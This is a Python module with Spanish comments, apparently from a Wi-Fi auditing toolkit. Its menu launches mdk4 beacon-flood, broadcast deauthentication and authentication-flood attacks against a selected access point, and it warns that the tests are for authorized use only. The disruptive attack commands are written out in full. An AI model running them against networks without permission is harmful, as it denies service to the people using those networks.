#!/usr/bin/env python3
"""Pruebas de estres/resiliencia con mdk4.

Uso EXCLUSIVO en pruebas de resistencia autorizadas sobre redes propias o con
permiso explicito. Son tecnicas disruptivas; usarlas contra terceros es ilegal.
"""

from utilitis.activeDisable import loadMonitorIface
from utilitis.terminal import launchInTerminal
from utilitis.common import RED, YELLOW, GRAY, RESET, requireTools, setChannel
from config.logEvent import logEvent


def stressMenu(target=None):
    """Menu de pruebas de estres con mdk4."""
    if not requireTools("mdk4"):
        return
    iface = loadMonitorIface()
    if not iface:
        print(f"{RED}[!] No hay interfaz en modo monitor.{RESET}")
        return

    print(f"\n{YELLOW}[!] AVISO: pruebas disruptivas. Solo con autorizacion expresa.{RESET}")
    print("1. Beacon flood (APs falsos aleatorios)")
    print("2. Deauth de estres a un objetivo (broadcast)")
    print("3. Authentication flood contra un AP")
    print("0. Cancelar")

    sel = input("Elige la prueba: ").strip()

    if sel == "1":
        cmd = f"mdk4 {iface} b"
        title = "mdk4: beacon flood"
    elif sel in ("2", "3"):
        if not target:
            print(f"{RED}[!] Necesitas un objetivo seleccionado (Opción 4).{RESET}")
            return
        bssid = target["bssid"]
        setChannel(iface, target["ch"])
        if sel == "2":
            cmd = f"mdk4 {iface} d -B {bssid}"
            title = "mdk4: deauth de estres"
        else:
            cmd = f"mdk4 {iface} a -a {bssid}"
            title = "mdk4: authentication flood"
    else:
        return

    print(f"{GRAY}[*] {title}. Cierra la ventana o Ctrl+C para detener.{RESET}")
    proc = launchInTerminal(title, cmd, keepOpen=True)
    if not proc:
        return
    logEvent(f"Prueba de estres: {title}")
    input("\nENTER para volver al menu (la prueba sigue en su ventana)...")
